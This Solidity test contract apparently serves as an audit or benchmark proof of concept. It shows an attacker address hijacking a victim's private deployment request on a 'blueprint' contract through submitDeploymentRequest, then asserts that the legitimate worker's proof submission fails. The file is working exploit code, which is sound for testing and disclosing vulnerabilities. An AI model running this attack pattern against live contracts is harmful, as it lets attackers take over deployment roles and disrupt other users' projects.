// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_542_L03_r1 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant WORKER = address(0xCAFE);
    address constant ATTACKER = address(0xDEAD);

    function exploit() internal override {
        _attacker(ATTACKER);
        _victim(VICTIM);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);

        bytes32 projectA = keccak256("projectA");
        bytes32 projectB = keccak256("projectB");
        string memory proposal = "proposal";
        string memory serverURL = "https://example.com";

        vm.prank(VICTIM);
        bytes32 reqA = blueprint.createProjectIDAndPrivateDeploymentRequest(projectA, proposal, WORKER, serverURL);

        vm.prank(VICTIM);
        bytes32 reqB = blueprint.createProjectIDAndPrivateDeploymentRequest(projectB, proposal, WORKER, serverURL);

        // Before probe: legitimate worker submits proof for request A
        bytes memory dataA = abi.encodeWithSelector(
            blueprint.submitProofOfDeployment.selector, projectA, reqA, "proofA"
        );
        vm.prank(WORKER);
        bool okBefore = _probe("privateWorkerProof", address(blueprint), dataA);
        assertTrue(okBefore, "before probe failed");

        // Attack: attacker tries to hijack request B via submitDeploymentRequest
        vm.prank(ATTACKER);
        (bool attackOk,) = address(blueprint).call(
            abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, projectB, reqB)
        );
        // If attack succeeds, deployWorkerAddr becomes ATTACKER; otherwise it reverts.

        // After probe: legitimate worker tries to submit proof for request B
        bytes memory dataB = abi.encodeWithSelector(
            blueprint.submitProofOfDeployment.selector, projectB, reqB, "proofB"
        );
        vm.prank(WORKER);
        bool okAfter = _probe("privateWorkerProof", address(blueprint), dataB);
        assertFalse(okAfter, "after probe should revert if hijacked");
    }
}
